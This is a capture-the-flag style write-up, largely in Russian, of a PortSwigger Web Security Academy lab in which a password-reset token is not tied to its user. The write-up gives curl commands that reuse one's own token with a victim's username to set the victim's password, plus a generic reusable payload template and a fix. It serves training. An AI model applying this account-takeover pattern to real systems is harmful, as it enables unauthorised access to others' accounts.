# Authentication — Password Reset Broken Logic

**Platform:** PortSwigger WSA | **Category:** Web / Authentication | **Difficulty:** Apprentice | **Date:** 2026-05-16 | **Status:** ✅

---

## Target
- **Host:** `0a51005c03b7b6468028cb0100380004.web-security-academy.net`
- **Уязвимость:** Токен сброса пароля не привязан к конкретному пользователю

---

## Суть

Механизм сброса пароля выдаёт токен и принимает его вместе с параметром `username` в POST-запросе. Сервер проверяет только валидность токена, но не проверяет, тому ли пользователю он был выдан. Получаем токен для своего аккаунта → меняем `username` на `carlos` → устанавливаем произвольный пароль.

---

## Разведка

- `GET /forgot-password` → форма запроса сброса
- Email client: `https://exploit-<id>.exploit-server.net/email` — ссылка с токеном приходит туда
- Токен в URL: `?temp-forgot-password-token=<token>`
- POST форма содержит поля: `temp-forgot-password-token`, `username`, `new-password-1`, `new-password-2`

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/forgot-password` | GET/POST | Запрос и подтверждение сброса пароля |

---

## Эксплуатация

### Шаги
1. Запросили сброс пароля для `wiener` (свой аккаунт)
2. Получили токен через Email client: `g8vr1chqf160zrnpcy9hv8b0bxx2uuz0`
3. Отправили POST с токеном, но `username=carlos` и новым паролем
4. Залогинились как `carlos` с новым паролем

### Итоговый пейлоад
```bash
LAB="https://<lab>.web-security-academy.net"
TOKEN="<token_from_email>"
NEW_PASS="hacked123"

# Сброс пароля carlos с токеном wiener
curl -s -X POST "$LAB/forgot-password?temp-forgot-password-token=$TOKEN" \
  -d "temp-forgot-password-token=$TOKEN&username=carlos&new-password-1=$NEW_PASS&new-password-2=$NEW_PASS"
```

---

## Лут

| Что | Значение |
|-----|----------|
| carlos password | `hacked123` (установлен нами) |

---

## Вывод

- Токен сброса должен быть намертво привязан к username на сервере — параметр `username` в POST вообще не должен существовать
- Правильная реализация: хранить `(token → username)` в БД, игнорировать любой username из запроса
- Email client — точка получения токена для своего аккаунта в лабах PortSwigger

---

## Пейлоады на будущее

```bash
# Паттерн: получить токен для себя, подставить чужой username
curl -X POST /forgot-password?temp-forgot-password-token=TOKEN \
  -d "temp-forgot-password-token=TOKEN&username=TARGET&new-password-1=pass&new-password-2=pass"
```

---

## References
- https://portswigger.net/web-security/authentication/other-mechanisms
